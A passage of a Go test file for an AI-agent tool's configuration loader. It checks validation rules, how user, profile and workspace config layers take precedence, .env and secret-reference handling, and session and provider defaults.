						Window:   time.Minute,
						Queue:    0,
					},
				},
			},
		},
		{
			name: "ShouldRejectDaemonOnlyAllowedKind",
			cfg: ExtensionsConfig{
				Resources: ExtensionsResourcesConfig{
					AllowedKinds: []resources.ResourceKind{resources.ResourceKind("unsupported.kind")},
				},
			},
			wantErrPath: "extensions.resources.allowed_kinds",
		},
		{
			name: "ShouldRejectInvalidResourceMaxScope",
			cfg: ExtensionsConfig{
				Resources: ExtensionsResourcesConfig{
					MaxScope: resources.ResourceScopeKind("session"),
				},
			},
			wantErrPath: "extensions.resources.max_scope",
		},
		{
			name: "ShouldRejectInvalidSnapshotRateLimit",
			cfg: ExtensionsConfig{
				Resources: ExtensionsResourcesConfig{
					SnapshotRateLimit: ExtensionsResourceRateLimitConfig{
						Requests: 0,
						Window:   time.Second,
					},
				},
			},
			wantErrPath: "extensions.resources.snapshot_rate_limit",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := tt.cfg.Validate()
			if tt.wantErrPath == "" {
				if err != nil {
					t.Fatalf("ExtensionsConfig.Validate() error = %v", err)
				}
				return
			}
			if err == nil {
				t.Fatal("ExtensionsConfig.Validate() error = nil, want validation failure")
			}
			if !strings.Contains(err.Error(), tt.wantErrPath) {
				t.Fatalf("ExtensionsConfig.Validate() error = %v, want %s context", err, tt.wantErrPath)
			}
		})
	}
}

func TestLoadRoundTripsExtensionsResourcePolicy(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[extensions.resources]
allowed_kinds = ["tool", "mcp_server"]
max_scope = "global"

[extensions.resources.snapshot_rate_limit]
requests = 3
window = "15s"
queue = 1

[extensions.resources.operator_write_rate_limit]
requests = 12
window = "1m"
queue = 0
`)

	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[extensions.resources]
allowed_kinds = ["tool"]
max_scope = "workspace"

[extensions.resources.snapshot_rate_limit]
requests = 1
window = "5s"
queue = 1
`)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if got, want := cfg.Extensions.Resources.AllowedKinds, []resources.ResourceKind{
		resources.ResourceKind("tool"),
	}; !slices.Equal(
		got,
		want,
	) {
		t.Fatalf("Load() AllowedKinds = %#v, want %#v", got, want)
	}
	if got, want := cfg.Extensions.Resources.MaxScope, resources.ResourceScopeKindWorkspace; got != want {
		t.Fatalf("Load() MaxScope = %q, want %q", got, want)
	}
	if got, want := cfg.Extensions.Resources.SnapshotRateLimit.Requests, 1; got != want {
		t.Fatalf("Load() SnapshotRateLimit.Requests = %d, want %d", got, want)
	}
	if got, want := cfg.Extensions.Resources.SnapshotRateLimit.Window, 5*time.Second; got != want {
		t.Fatalf("Load() SnapshotRateLimit.Window = %s, want %s", got, want)
	}
	if got, want := cfg.Extensions.Resources.OperatorWriteRateLimit.Requests, 12; got != want {
		t.Fatalf("Load() OperatorWriteRateLimit.Requests = %d, want %d", got, want)
	}
	if got, want := cfg.Extensions.Resources.OperatorWriteRateLimit.Window, time.Minute; got != want {
		t.Fatalf("Load() OperatorWriteRateLimit.Window = %s, want %s", got, want)
	}
}

func TestValidateRejectsInvalidPorts(t *testing.T) {
	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	tests := []struct {
		name string
		port int
	}{
		{name: "zero", port: 0},
		{name: "too high", port: 65536},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			cfg := DefaultWithHome(homePaths)
			cfg.HTTP.Port = tt.port

			if err := cfg.Validate(); err == nil {
				t.Fatalf("Validate() error = nil for port %d", tt.port)
			}
		})
	}
}

func TestValidateRejectsUnknownPermissionMode(t *testing.T) {
	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	cfg := DefaultWithHome(homePaths)
	cfg.Permissions.Mode = PermissionMode("maybe")
	if err := cfg.Validate(); err == nil {
		t.Fatal("Validate() error = nil, want non-nil")
	}
}

func TestValidateWrapsHooksConfigErrors(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	cfg := DefaultWithHome(homePaths)
	cfg.Hooks.Declarations = []hookspkg.HookDecl{{
		Name:   "broken-hook",
		Event:  "bad.event",
		Source: hookspkg.HookSourceConfig,
	}}

	err = cfg.Validate()
	if err == nil {
		t.Fatal("Validate() error = nil, want non-nil")
	}
	if !strings.Contains(err.Error(), "validate hooks config") {
		t.Fatalf("Validate() error = %q, want hooks config context", err)
	}
}

func TestLoadRejectsNonPositiveSkillsPollInterval(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[skills]
poll_interval = "0s"
`)

	_, err = Load(WithWorkspaceRoot(workspaceRoot))
	if err == nil {
		t.Fatal("Load() error = nil, want non-nil")
	}
	if !strings.Contains(err.Error(), "skills.poll_interval") {
		t.Fatalf("Load() error = %v, want skills.poll_interval in message", err)
	}
}

func TestLoadUsesDotEnvForCompozyHomeWithoutMutatingProcessEnv(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "dotenv-home")

	unsetEnvForTest(t, "COMPOZY_HOME")
	writeFile(t, filepath.Join(workspaceRoot, ".env"), "COMPOZY_HOME="+homeRoot+"\n")

	homePaths, err := ResolveHomePathsFrom(homeRoot)
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}
	writeFile(t, homePaths.ConfigFile, `
[defaults]
agent = "dotenv-agent"
`)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if cfg.Defaults.Agent != "dotenv-agent" {
		t.Fatalf("Load() Defaults.Agent = %q, want %q", cfg.Defaults.Agent, "dotenv-agent")
	}
	if _, ok := os.LookupEnv("COMPOZY_HOME"); ok {
		t.Fatal("Load() mutated process COMPOZY_HOME, want workspace dotenv scoped to the current load only")
	}
}

func TestLoadForHomeKeepsWebhookSecretRefsUnresolvedAcrossWorkspaceLoads(t *testing.T) {
	const secretEnv = "COMPOZY_CONFIG_TASK09_WEBHOOK_SECRET"

	unsetEnvForTest(t, secretEnv)

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[automation]
timezone = "UTC"
max_concurrent_jobs = 1
default_fire_limit = { max = 1, window = "5m" }

[[automation.triggers]]
scope = "global"
name = "deploy"
event = "webhook"
endpoint_slug = "deploy-review"
agent = "summarizer"
prompt = "Review {{ index .Data \"payload\" }}"
	webhook_secret_ref = "env:`+secretEnv+`"
	`)

	workspaceWithEnv := t.TempDir()
	writeFile(t, filepath.Join(workspaceWithEnv, ".env"), secretEnv+"=workspace-only-secret\n")

	cfg, err := LoadForHome(homePaths, WithWorkspaceRoot(workspaceWithEnv))
	if err != nil {
		t.Fatalf("LoadForHome(workspaceWithEnv) error = %v", err)
	}
	if got, want := cfg.Automation.Triggers[0].WebhookSecretRef, "env:"+secretEnv; got != want {
		t.Fatalf("LoadForHome(workspaceWithEnv) WebhookSecretRef = %q, want %q", got, want)
	}

	workspaceWithoutEnv := t.TempDir()
	cfg, err = LoadForHome(homePaths, WithWorkspaceRoot(workspaceWithoutEnv))
	if err != nil {
		t.Fatalf("LoadForHome(workspaceWithoutEnv) error = %v", err)
	}
	if got, want := cfg.Automation.Triggers[0].WebhookSecretRef, "env:"+secretEnv; got != want {
		t.Fatalf("LoadForHome(workspaceWithoutEnv) WebhookSecretRef = %q, want %q", got, want)
	}
}

// not parallel: subtests mutate the process catalog-source environment.
func TestMarketplaceCatalogEnvironmentLifecycle(t *testing.T) {
	const localCatalog = "file:///tmp/compozy-checkout/catalog"

	t.Run("Should use the process catalog source without persisting it", func(t *testing.T) {
		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		if err := EnsureHomeLayout(homePaths); err != nil {
			t.Fatalf("EnsureHomeLayout() error = %v", err)
		}
		writeFile(t, homePaths.ConfigFile, `[marketplace.catalog]
base_url = "https://catalog.example.test"
`)

		t.Setenv("COMPOZY_MARKETPLACE_CATALOG_BASE_URL", localCatalog)
		cfg, err := LoadForHome(homePaths)
		if err != nil {
			t.Fatalf("LoadForHome() error = %v", err)
		}
		if got := cfg.Marketplace.Catalog.EffectiveBaseURL(); got != localCatalog {
			t.Fatalf("Marketplace base URL = %q, want environment override %q", got, localCatalog)
		}
		persisted, err := os.ReadFile(homePaths.ConfigFile)
		if err != nil {
			t.Fatalf("ReadFile(config.toml) error = %v", err)
		}
		if strings.Contains(string(persisted), localCatalog) {
			t.Fatalf("config.toml = %q, want process override to remain ephemeral", persisted)
		}
	})

	t.Run("Should preserve the process catalog source across config writes", func(t *testing.T) {
		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		target, err := ResolveConfigWriteTarget(homePaths, "", WriteScopeUser, "")
		if err != nil {
			t.Fatalf("ResolveConfigWriteTarget() error = %v", err)
		}
		t.Setenv("COMPOZY_MARKETPLACE_CATALOG_BASE_URL", localCatalog)

		cfg, err := EditConfigOverlay(homePaths, "", target, func(editor *OverlayEditor) error {
			return editor.SetValue([]string{"defaults", "agent"}, "general")
		})
		if err != nil {
			t.Fatalf("EditConfigOverlay() error = %v", err)
		}
		if got := cfg.Marketplace.Catalog.EffectiveBaseURL(); got != localCatalog {
			t.Fatalf("Marketplace base URL after write = %q, want runtime override %q", got, localCatalog)
		}
		persisted, err := os.ReadFile(homePaths.ConfigFile)
		if err != nil {
			t.Fatalf("ReadFile(config.toml) error = %v", err)
		}
		if strings.Contains(string(persisted), localCatalog) {
			t.Fatalf("config.toml = %q, want runtime override to remain ephemeral", persisted)
		}
	})
}

func TestLoadWithoutDotEnvOptionIgnoresDotEnv(t *testing.T) {
	workspaceRoot := t.TempDir()
	envHome := filepath.Join(t.TempDir(), "dotenv-home")
	overrideHome := filepath.Join(t.TempDir(), "override-home")

	t.Setenv("COMPOZY_HOME", overrideHome)
	writeFile(t, filepath.Join(workspaceRoot, ".env"), "COMPOZY_HOME="+envHome+"\n")

	overridePaths, err := ResolveHomePathsFrom(overrideHome)
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot), withoutDotEnv())
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if cfg.Daemon.Socket != overridePaths.DaemonSocket {
		t.Fatalf("Load() Daemon.Socket = %q, want %q", cfg.Daemon.Socket, overridePaths.DaemonSocket)
	}
}

func TestLoadWithoutValidationReturnsMergedConfig(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[http]
host = "localhost"
port = 0
`)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot), withoutValidation())
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	if cfg.HTTP.Port != 0 {
		t.Fatalf("Load() HTTP.Port = %d, want 0", cfg.HTTP.Port)
	}
}

func TestLoadMissingConfigReturnsDefaults(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	want := DefaultWithHome(homePaths)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}

	if cfg.HTTP != want.HTTP || cfg.Defaults != want.Defaults || cfg.Limits != want.Limits ||
		cfg.Permissions != want.Permissions {
		t.Fatalf("Load() = %#v, want defaults %#v", cfg, want)
	}
	if cfg.Limits.MaxConcurrentAgents != 0 {
		t.Fatalf("Load() MaxConcurrentAgents = %d, want no limit for an absent key", cfg.Limits.MaxConcurrentAgents)
	}
	if cfg.Daemon.Socket != want.Daemon.Socket {
		t.Fatalf("Load() Daemon.Socket = %q, want %q", cfg.Daemon.Socket, want.Daemon.Socket)
	}
	if cfg.Skills.Enabled != want.Skills.Enabled || cfg.Skills.PollInterval != want.Skills.PollInterval ||
		!slices.Equal(cfg.Skills.DisabledSkills, want.Skills.DisabledSkills) {
		t.Fatalf("Load() Skills = %#v, want %#v", cfg.Skills, want.Skills)
	}
	if !cfg.Roles.AutoTitle.Enabled {
		t.Fatal("Load() Roles.AutoTitle.Enabled = false, want true by default")
	}
}

func TestDefaultConfigUsesResolvedHomePaths(t *testing.T) {
	t.Run("Should resolve factory defaults from the operator home", func(t *testing.T) {
		t.Setenv("COMPOZY_HOME", "")

		cfg, err := defaultConfig()
		if err != nil {
			t.Fatalf("defaultConfig() error = %v", err)
		}
		if cfg.HTTP.Port != 2123 || cfg.Defaults.Agent != DefaultAgentName {
			t.Fatalf("defaultConfig() = %#v", cfg)
		}
		if cfg.Permissions.Mode != PermissionModeApproveAll {
			t.Fatalf("defaultConfig() Permissions.Mode = %q, want %q", cfg.Permissions.Mode, PermissionModeApproveAll)
		}
		if !cfg.Skills.Enabled {
			t.Fatal("defaultConfig() Skills.Enabled = false, want true")
		}
		if got, want := cfg.Skills.PollInterval, 3*time.Second; got != want {
			t.Fatalf("defaultConfig() Skills.PollInterval = %s, want %s", got, want)
		}
	})
}

func TestProfileConfigLayersComposeInSpecificityOrder(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	workspaceRoot := t.TempDir()
	profileName := "marketing"
	layers := []struct {
		path  string
		value int
	}{
		{path: homePaths.ConfigFile, value: 2},
		{path: profileConfigFile(homePaths, profileName), value: 3},
		{path: workspaceConfigFile(workspaceRoot), value: 4},
		{path: workspaceProfileConfigFile(workspaceRoot, profileName), value: 5},
	}
	for _, layer := range layers {
		writeFile(t, layer.path, fmt.Sprintf("[limits]\nmax_concurrent_agents = %d\n", layer.value))
	}
	writeFile(t, profileMCPJSONFile(homePaths, profileName), `{
  "mcpServers": {"layered": {"command": "profile-sidecar"}}
}`)
	writeFile(t, workspaceProfileMCPJSONFile(workspaceRoot, profileName), `{
  "mcpServers": {"layered": {"command": "workspace-profile-sidecar"}}
}`)

	cfg, err := LoadForHome(
		homePaths,
		WithWorkspaceRoot(workspaceRoot),
		WithProfile(profileName),
	)
	if err != nil {
		t.Fatalf("LoadForHome(profile layers) error = %v", err)
	}
	if got, want := cfg.Limits.MaxConcurrentAgents, 5; got != want {
		t.Fatalf("MaxConcurrentAgents = %d, want workspace-profile winner %d", got, want)
	}
	if len(cfg.MCPServers) != 1 || cfg.MCPServers[0].Command != "workspace-profile-sidecar" {
		t.Fatalf("MCPServers = %#v, want workspace-profile sidecar winner", cfg.MCPServers)
	}

	if err := os.Remove(workspaceProfileConfigFile(workspaceRoot, profileName)); err != nil {
		t.Fatalf("Remove(workspace profile config) error = %v", err)
	}
	if err := os.Remove(workspaceProfileMCPJSONFile(workspaceRoot, profileName)); err != nil {
		t.Fatalf("Remove(workspace profile MCP) error = %v", err)
	}
	cfg, err = LoadForHome(homePaths, WithWorkspaceRoot(workspaceRoot), WithProfile(profileName))
	if err != nil {
		t.Fatalf("LoadForHome(profile fallback) error = %v", err)
	}
	if got, want := cfg.Limits.MaxConcurrentAgents, 4; got != want {
		t.Fatalf("MaxConcurrentAgents fallback = %d, want workspace winner %d", got, want)
	}
	if len(cfg.MCPServers) != 1 || cfg.MCPServers[0].Command != "profile-sidecar" {
		t.Fatalf("MCPServers fallback = %#v, want personal profile sidecar", cfg.MCPServers)
	}
}

func TestWriteOverrideLayers(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	workspaceRoot := t.TempDir()

	tests := []struct {
		name       string
		target     WriteTarget
		wantLayers []configLayerPath
	}{
		{
			name: "Should return no layers for a user target without workspace or profile",
			target: WriteTarget{
				scope: WriteScopeUser,
			},
		},
		{
			name: "Should include profile workspace and workspace profile layers for a user target",
			target: WriteTarget{
				scope:         WriteScopeUser,
				workspaceRoot: workspaceRoot,
				profileName:   "marketing",
			},
			wantLayers: []configLayerPath{
				{name: RoleFieldSourceProfile, path: profileConfigFile(homePaths, "marketing")},
				{name: RoleFieldSourceWorkspace, path: workspaceConfigFile(workspaceRoot)},
				{name: RoleFieldSourceWorkspaceProfile, path: workspaceProfileConfigFile(workspaceRoot, "marketing")},
			},
		},
		{
			name: "Should include workspace and workspace profile layers for a profile target",
			target: WriteTarget{
				scope:         WriteScopeProfile,
				workspaceRoot: workspaceRoot,
				profileName:   "marketing",
			},
			wantLayers: []configLayerPath{
				{name: RoleFieldSourceWorkspace, path: workspaceConfigFile(workspaceRoot)},
				{name: RoleFieldSourceWorkspaceProfile, path: workspaceProfileConfigFile(workspaceRoot, "marketing")},
			},
		},
		{
			name: "Should include only workspace profile for a workspace target",
			target: WriteTarget{
				scope:         WriteScopeWorkspace,
				workspaceRoot: workspaceRoot,
				profileName:   "marketing",
			},
			wantLayers: []configLayerPath{
				{name: RoleFieldSourceWorkspaceProfile, path: workspaceProfileConfigFile(workspaceRoot, "marketing")},
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			if got := higherPrecedenceConfigLayers(
				homePaths,
				tc.target.workspaceRoot,
				tc.target,
			); !slices.Equal(
				got,
				tc.wantLayers,
			) {
				t.Fatalf("higherPrecedenceConfigLayers() = %#v, want %#v", got, tc.wantLayers)
			}
		})
	}
}

func TestProfileConfigOverlayRejectsMachineOnlyKeys(t *testing.T) {
	t.Parallel()

	t.Run("Should allow palette personalization", func(t *testing.T) {
		t.Parallel()

		if _, err := loadProfileConfigOverlayBytes(
			[]byte("[cmd_palette]\npersonalization = false\n"),
			"profile.toml",
		); err != nil {
			t.Fatalf("loadProfileConfigOverlayBytes(cmd_palette) error = %v", err)
		}
	})

	t.Run("Should reject every machine-only root and global shortcut binding", func(t *testing.T) {
		t.Parallel()

		inputs := []string{
			"[http]\nport = 9999\n",
			"[observability]\nenabled = false\n",
			"[window_manager.global_shortcuts]\nsummon = \"meta+KeyK\"\n",
			"[tools.clarify]\ntimeout = \"5m\"\n",
			"[client]\nrequest_timeout = \"2m\"\n",
		}
		for _, input := range inputs {
			_, err := loadProfileConfigOverlayBytes([]byte(input), "profile.toml")
			validation, validationOK := errors.AsType[ValidationError](err)
			if !validationOK || validation.Code != "profile_config_key_denied" {
				t.Fatalf("loadProfileConfigOverlayBytes(%q) error = %#v, want profile_config_key_denied", input, err)
			}
			if !strings.Contains(err.Error(), "--scope user") {
				t.Fatalf("denied profile overlay error = %q, want user-scope guidance", err)
			}
		}
	})
}

func TestProfileWriteTargetsUsePersonalProfileDirectory(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	configTarget, err := ResolveConfigWriteTarget(homePaths, "", WriteScopeProfile, "marketing")
	if err != nil {
		t.Fatalf("ResolveConfigWriteTarget(profile) error = %v", err)
	}
	mcpTarget, err := ResolveMCPSidecarWriteTarget(homePaths, "", WriteScopeProfile, "marketing")
	if err != nil {
		t.Fatalf("ResolveMCPSidecarWriteTarget(profile) error = %v", err)
	}
	if got, want := configTarget.Path(), filepath.Join(homePaths.ProfilesDir, "marketing", ConfigName); got != want {
		t.Fatalf("profile config target = %q, want %q", got, want)
	}
	if got, want := mcpTarget.Path(), filepath.Join(homePaths.ProfilesDir, "marketing", MCPJSONName); got != want {
		t.Fatalf("profile MCP target = %q, want %q", got, want)
	}
	if _, err := ResolveConfigWriteTarget(homePaths, "", WriteScopeProfile, "Marketing"); err == nil {
		t.Fatal("ResolveConfigWriteTarget(invalid profile) error = nil, want name rejection")
	} else if !strings.Contains(err.Error(), "resource profile name") {
		t.Fatalf("ResolveConfigWriteTarget(invalid profile) error = %v, want resource profile validation", err)
	}
}

func TestInspectProfileLayerFilesReportsOrphansWithoutApplyingThem(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	workspaceRoot := t.TempDir()
	writeFile(
		t,
		filepath.Join(homePaths.ProfilesDir, "ghost", ConfigName),
		"[defaults]\nprovider = \"orphan-provider\"\n",
	)
	writeFile(
		t,
		filepath.Join(workspaceRoot, DirName, ProfilesDirName, "ghost", MCPJSONName),
		`{"mcpServers":{"orphan-server":{"command":"orphan"}}}`,
	)

	diagnostics, err := InspectProfileLayerFiles(homePaths, workspaceRoot, []string{"marketing"})
	if err != nil {
		t.Fatalf("InspectProfileLayerFiles() error = %v", err)
	}
	if got, want := len(diagnostics), 2; got != want {
		t.Fatalf("InspectProfileLayerFiles() diagnostics = %#v, want %d", diagnostics, want)
	}
	for _, diagnostic := range diagnostics {
		if diagnostic.Code != ProfileLayerOrphanedCode || diagnostic.Profile != "ghost" {
			t.Fatalf("profile layer diagnostic = %#v, want ghost orphan", diagnostic)
		}
	}
	loaded, err := LoadForHome(homePaths, WithWorkspaceRoot(workspaceRoot), withoutDotEnv())
	if err != nil {
		t.Fatalf("LoadForHome() error = %v", err)
	}
	if loaded.Defaults.Provider == "orphan-provider" {
		t.Fatal("LoadForHome() applied an orphan profile config")
	}
	if slices.ContainsFunc(loaded.MCPServers, func(server MCPServer) bool { return server.Name == "orphan-server" }) {
		t.Fatal("LoadForHome() applied an orphan profile MCP sidecar")
	}
}

func TestLoadSessionRuntimeDefaultsStayWithTheirProvider(t *testing.T) {
	t.Parallel()

	const userDefaults = `
[defaults]
agent = "general"
provider = "codex"
model = "gpt-5.6-terra"
reasoning_effort = "high"
`
	for _, testCase := range []struct {
		name          string
		profile       string
		workspace     string
		wantProvider  string
		wantModel     string
		wantReasoning string
	}{
		{
			name:          "Should load the saved session runtime from the user layer",
			wantProvider:  "codex",
			wantModel:     "gpt-5.6-terra",
			wantReasoning: "high",
		},
		{
			name:          "Should inherit the saved model when a layer repeats the provider",
			workspace:     "[defaults]\nprovider = \"codex\"\n",
			wantProvider:  "codex",
			wantModel:     "gpt-5.6-terra",
			wantReasoning: "high",
		},
		{
			name:         "Should drop the inherited model when a profile switches provider",
			profile:      "[defaults]\nprovider = \"claude\"\n",
			wantProvider: "claude",
		},
		{
			name:          "Should apply the profile's own model for its provider",
			profile:       "[defaults]\nprovider = \"claude\"\nmodel = \"claude-opus-5\"\nreasoning_effort = \"max\"\n",
			workspace:     "[defaults]\nprovider = \"claude\"\n",
			wantProvider:  "claude",
			wantModel:     "claude-opus-5",
			wantReasoning: "max",
		},
		{
			name:          "Should refine only the model when a layer leaves the provider alone",
			workspace:     "[defaults]\nmodel = \"gpt-5.6-luna\"\n",
			wantProvider:  "codex",
			wantModel:     "gpt-5.6-luna",
			wantReasoning: "high",
		},
	} {
		t.Run(testCase.name, func(t *testing.T) {
			t.Parallel()

			homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
			if err != nil {
				t.Fatalf("ResolveHomePathsFrom() error = %v", err)
			}
			workspaceRoot := t.TempDir()
			writeFile(t, homePaths.ConfigFile, userDefaults)
			options := []LoadOption{WithWorkspaceRoot(workspaceRoot), withoutDotEnv()}
			if testCase.profile != "" {
				writeFile(t, profileConfigFile(homePaths, "work"), testCase.profile)
				options = append(options, WithProfile("work"))
			}
			if testCase.workspace != "" {
				writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), testCase.workspace)
			}

			cfg, err := LoadForHome(homePaths, options...)
			if err != nil {
				t.Fatalf("LoadForHome() error = %v", err)
			}
			got := cfg.Defaults
			if got.Provider != testCase.wantProvider || got.Model != testCase.wantModel ||
				got.ReasoningEffort != testCase.wantReasoning {
				t.Fatalf("Defaults = %s/%s/%s, want %s/%s/%s",
					got.Provider, got.Model, got.ReasoningEffort,
					testCase.wantProvider, testCase.wantModel, testCase.wantReasoning)
			}
		})
	}
}

func TestDefaultsConfigValidateSessionRuntime(t *testing.T) {
	t.Parallel()

	for _, testCase := range []struct {
		name     string
		defaults DefaultsConfig
		wantPath string
	}{
		{
			name:     "Should require a provider for the saved model",
			defaults: DefaultsConfig{Agent: "general", Model: "gpt-5.6-terra"},
			wantPath: configDefaultsModelPath,
		},
		{
			name:     "Should require a provider for the saved reasoning",
			defaults: DefaultsConfig{Agent: "general", ReasoningEffort: "high"},
			wantPath: configDefaultsReasoningEffortPath,
		},
		{
			name:     "Should reject a malformed reasoning effort",
			defaults: DefaultsConfig{Agent: "general", Provider: "codex", ReasoningEffort: "very high"},
			wantPath: configDefaultsReasoningEffortPath,
		},
		{
			name:     "Should accept a provider-bound model and reasoning",
			defaults: DefaultsConfig{Agent: "general", Provider: "codex", Model: "gpt-5.6-terra", ReasoningEffort: "high"},
		},
	} {
		t.Run(testCase.name, func(t *testing.T) {
			t.Parallel()

			err := testCase.defaults.Validate()
			if testCase.wantPath == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), testCase.wantPath) {
				t.Fatalf("Validate() error = %v, want %s", err, testCase.wantPath)
			}
		})
	}
}

func writeFile(t *testing.T, path string, contents string) {
	t.Helper()

	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("MkdirAll(%q) error = %v", path, err)
	}
	if err := os.WriteFile(path, []byte(strings.TrimLeft(contents, "\n")), 0o644); err != nil {
		t.Fatalf("WriteFile(%q) error = %v", path, err)
	}
}

func unsetEnvForTest(t *testing.T, key string) {
	t.Helper()

	value, hadValue := os.LookupEnv(key)
	if err := os.Unsetenv(key); err != nil {
		t.Fatalf("Unsetenv(%q) error = %v", key, err)
	}

	t.Cleanup(func() {
		var err error
		if hadValue {
			err = os.Setenv(key, value)
		} else {
			err = os.Unsetenv(key)
		}
		if err != nil {
			t.Fatalf("restore env %q error = %v", key, err)
		}
	})
}

func TestSessionStopConfig(t *testing.T) {
	t.Parallel()
	t.Run("Should default to ten seconds and preserve an omitted override", func(t *testing.T) {
		t.Parallel()
		cfg := defaultSessionConfig()
		sessionOverlay{}.Apply(&cfg)
		if cfg.Stop.CooperativeGrace != 10*time.Second {
			t.Fatalf("default grace=%s", cfg.Stop.CooperativeGrace)
		}
		grace := 7 * time.Second
		sessionOverlay{Stop: sessionStopOverlay{CooperativeGrace: &grace}}.Apply(&cfg)
		if cfg.Stop.CooperativeGrace != grace {
			t.Fatalf("override grace=%s", cfg.Stop.CooperativeGrace)
		}
	})
	t.Run("Should reject nonpositive cooperative grace", func(t *testing.T) {
		t.Parallel()
		for _, grace := range []time.Duration{0, -time.Second} {
			cfg := defaultSessionConfig()
			cfg.Stop.CooperativeGrace = grace
			if err := cfg.Validate(); err == nil || !strings.Contains(err.Error(), "session.stop.cooperative_grace") {
				t.Fatalf("Validate(%s)=%v", grace, err)
			}
		}
	})
}

func TestSessionAuthRecoveryConfig(t *testing.T) {
	t.Run("Should reject auth recovery settings in workspace files", func(t *testing.T) {
		t.Parallel()
		for _, setting := range []string{`enabled = false`, `window = "2m"`, `initial_delay = "1s"`, `max_delay = "1m"`} {
			_, err := loadWorkspaceConfigOverlayBytes(
				[]byte("[session.auth_recovery]\n"+setting+"\n"),
				"workspace.toml",
			)
			if err == nil || !strings.Contains(err.Error(), "session.auth_recovery settings are global-only") {
				t.Fatalf("workspace setting %s: %v, want global-only rejection", setting, err)
			}
		}
	})
	t.Parallel()
	t.Run("Should back off from fifteen seconds to a one minute cap inside a ten minute window", func(t *testing.T) {
		t.Parallel()
		cfg := defaultSessionConfig()
		sessionOverlay{}.Apply(&cfg)
		want := []time.Duration{15 * time.Second, 30 * time.Second}
		for range 9 {
			want = append(want, time.Minute)
		}
